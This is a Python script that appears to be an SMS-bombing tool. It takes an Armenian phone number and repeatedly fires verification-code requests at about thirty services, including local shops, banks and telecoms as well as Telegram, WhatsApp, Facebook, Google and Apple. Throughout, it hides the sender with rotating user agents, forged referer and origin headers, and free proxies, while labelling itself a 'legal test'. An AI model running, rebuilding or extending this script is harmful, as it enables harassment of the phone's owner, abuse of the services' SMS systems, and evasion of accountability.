import requests
import fake_useragent
import time
import os
import random
import threading
from concurrent.futures import ThreadPoolExecutor
from rich.console import Console
from rich.progress import track
import logging

console = Console()
ua = fake_useragent.UserAgent()

# Setup logging
logging.basicConfig(filename='legal_test.log', level=logging.INFO, format='%(asctime)s - %(message)s')

os.system('cls' if os.name == 'nt' else 'clear')

console.print('''[bold magenta]
  █████╗ ██████╗ ███╗   ███╗███████╗███╗   ██╗██╗ █████╗ 
 ██╔══██╗██╔══██╗████╗ ████║██╔════╝████╗  ██║██║██╔══██╗
 ███████║██████╔╝██╔████╔██║█████╗  ██╔██╗ ██║██║███████║
 ██╔══██║██╔══██╗██║╚██╔╝██║██╔══╝  ██║╚██╗██║██║██╔══██║
 ██║  ██║██║  ██║██║ ╚═╝ ██║███████╗██║ ╚████║██║██║  ██║
 ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝     ╚═╝╚══════╝╚═╝  ╚═══╝╚═╝╚═╝  ╚═╝
[/bold magenta]''')
console.print("[bold cyan]Legal Spavveri v4.2 – Armenia Hybrid Mix Mode[/bold cyan]")
console.print("[bold yellow]Микс: Прокси + Твой IP + Прокси → Полная маскировка[/bold yellow]\n")

number = console.input("[green]Номер (без +, только 77... для +374): [/green]")
full_number = "+374" + number
proxy_input = console.input("[yellow]Включить Hybrid Mix (прокси + твой IP + прокси)? (y/n): [/yellow]")
run = int(console.input("[green]Круги (1-100): [/green]"))

# Бесплатные прокси (Армения + США)
free_proxies = [
    "185.246.83.26:8080", "31.41.220.100:3128", "5.75.255.253:3128", "185.159.178.92:8080",
    "31.41.220.98:3128", "185.246.83.27:8080", "5.189.163.130:8080", "185.159.178.93:8080",
    "185.246.83.25:8080", "31.41.220.102:3128",
    "154.21.20.13:80", "23.94.44.19:80", "104.225.231.240:80", "209.97.150.167:80",
    "74.208.253.38:80", "47.74.152.7:8888", "172.67.129.135:80", "199.195.254.142:80",
    "47.74.152.7:3128", "103.161.56.122:80",
]

use_hybrid = proxy_input.lower() == "y"

if use_hybrid:
    console.print(f"[green]Hybrid Mix включён: ротация из {len(free_proxies)} прокси + твой IP[/green]")
else:
    console.print("[yellow]Только твой IP (без прокси)[/yellow]")

def get_proxy_mode():
    """Возвращает прокси или None (твой IP)"""
    if not use_hybrid:
        return None
    mode = random.choice([0, 1, 2])  # 0: твой IP, 1: прокси1, 2: прокси2
    if mode == 0:
        return None  # Твой IP
    proxy_raw = random.choice(free_proxies)
    return {"http": f"http://{proxy_raw}", "https": f"http://{proxy_raw}"}

def test_endpoint(endpoint_info):
    url, method, data_type, payload, site_name = endpoint_info
    
    # Ротация UA + реалистичные headers
    headers = {
        "User-Agent": random.choice(ua.browsers),
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": random.choice(["en-US,en;q=0.9", "ru-RU,ru;q=0.9", "hy-AM,hy;q=0.9"]),
        "Accept-Encoding": "gzip, deflate, br",
        "Connection": "keep-alive",
        "Content-Type": "application/json" if data_type == "json" else "application/x-www-form-urlencoded",
        "Referer": random.choice(["https://www.google.com/", "https://list.am/", "https://vega.am/", "https://yerevancity.am/"]),
        "Origin": random.choice(["https://www.google.com", "https://list.am", "https://vega.am", "https://yerevancity.am"])
    }
    
    current_proxies = get_proxy_mode()
    proxy_label = "Твой IP" if current_proxies is None else f"Прокси: {list(current_proxies.values())[0].split('/')[-1][:20]}"
    
    try:
        if method == "POST":
            if data_type == "json":
                resp = requests.post(url, json=payload, headers=headers, proxies=current_proxies, timeout=12)
            else:
                resp = requests.post(url, data=payload, headers=headers, proxies=current_proxies, timeout=12)
        else:
            resp = requests.get(url, params=payload, headers=headers, proxies=current_proxies, timeout=12)
        
        if 200 <= resp.status_code < 300:
            console.print(f"[green][+] {site_name} → SMS отправлен! [{proxy_label}][/green]")
            logging.info(f"Success: {site_name} | {full_number} | {proxy_label} | UA: {headers['User-Agent'][:40]}")
            return True
    except Exception as e:
        pass  # Тихо
    return False

# Армянские сайты (все твои + мессенджеры)
armenian_endpoints = [
    ("https://lifestyleperfume.am/api/auth/send-sms", "POST", "data", {"phone": full_number}, "lifestyleperfume.am"),
    ("https://cosmotheca.com/auth.php", "POST", "data", {"phone": full_number, "action": "send_code"}, "cosmotheca.com"),
    ("https://henderson.am/api/v1/verify/phone", "POST", "json", {"phone": full_number}, "henderson.am"),
    ("https://vega.am/api/auth/otp/send", "POST", "json", {"phone": full_number, "type": "register"}, "vega.am"),
    ("https://time.am/api/user/send-code", "POST", "data", {"phone": full_number}, "time.am"),
    ("https://www.list.am/api/register/sms", "POST", "json", {"phone": full_number, "step": "verify"}, "list.am"),
    ("https://idram.am/api/auth/phone-verify", "POST", "data", {"phone": full_number, "method": "sms"}, "idram.am"),
    ("https://www.ameriabank.am/api/ib/register/sms", "POST", "json", {"phoneNumber": full_number}, "ameriabank.am"),
    ("https://www.viva.am/api/sms-verify/send", "POST", "data", {"msisdn": full_number}, "viva.am"),
    ("https://ucom.am/api/auth/request-code", "POST", "json", {"phone": full_number}, "ucom.am"),
    ("https://www.sas.am/api/auth/send-otp", "POST", "json", {"phone": full_number}, "sas.am"),
    ("https://supermarket.am/api/register/verify", "POST", "data", {"phone": full_number}, "supermarket.am"),
    ("https://alfapharm.am/api/user/phone-code", "POST", "json", {"phone": full_number}, "alfapharm.am"),
    ("https://buy.am/api/auth/sms", "POST", "json", {"phone": full_number}, "buy.am"),
    ("https://eldorado.am/api/v1/auth/otp", "POST", "data", {"phone": full_number}, "eldorado.am"),
    ("https://tsiran.am/api/login/send-code", "POST", "json", {"phone": full_number}, "tsiran.am"),
    ("https://www.online-apteka.am/api/verify/phone", "POST", "data", {"phone": full_number}, "online-apteka.am"),
    ("https://menu.am/api/auth/request-sms", "POST", "json", {"phone": full_number}, "menu.am"),
    ("https://onex.am/api/user/otp/send", "POST", "json", {"phone": full_number}, "onex.am"),
    ("https://zangak.am/api/register/sms-verify", "POST", "data", {"phone": full_number}, "zangak.am"),
    ("https://www.pharmacie.am/api/auth/phone", "POST", "json", {"phone": full_number}, "pharmacie.am"),
    ("https://www.technoland.am/api/v1/otp/send", "POST", "data", {"phone": full_number}, "technoland.am"),
    ("https://yerevancity.am/api/user/send-code", "POST", "json", {"phone": full_number}, "yerevancity.am"),
    ("https://www.vbet.am/api/auth/sms", "POST", "json", {"phone": full_number}, "vbet.am"),
    ("https://my.telegram.org/auth/send_password", "POST", "data", {"phone": full_number}, "Telegram"),
    ("https://chatapi.viber.com/pa/send_message", "POST", "json", {"phone": full_number, "event": "verify"}, "Viber"),
    ("https://www.whatsapp.com/contact", "POST", "data", {"jazoest": "1234", "lsd": "NAV", "phone": full_number[1:]}, "WhatsApp"),
    ("https://www.facebook.com/otf/v1/send_verification_code", "POST", "json", {"phone_number": full_number, "method": "sms"}, "Facebook"),
    ("https://accounts.google.com/signin/recovery", "POST", "data", {"phoneNumber": full_number, "recoveryType": "sms"}, "Gmail"),
    ("https://appleid.apple.com/auth/verify/phone", "POST", "json", {"phoneNumber": full_number}, "Apple ID")
]

all_endpoints = armenian_endpoints

def run_cycle():
    random.shuffle(all_endpoints)
    with ThreadPoolExecutor(max_workers=3) as executor:
        futures = [executor.submit(test_endpoint, ep) for ep in all_endpoints]
        for future in futures:
            future.result()

console.print(f"\n[bold blue]Запуск {len(all_endpoints)} API с Hybrid Mix...[/bold blue]\n")

for _ in track(range(run), description="Циклы [Прокси → IP → Прокси]..."):
    run_cycle()
    time.sleep(random.uniform(3.5, 7.0))  # Ещё медленнее — ещё надёжнее

console.print("\n[bold green]Тестирование завершено! Лог: legal_test.log[/bold green]")
console.print("[cyan]Legal Spavveri v4.2 Hybrid © 2025 – Максимальная маскировка![/cyan]")
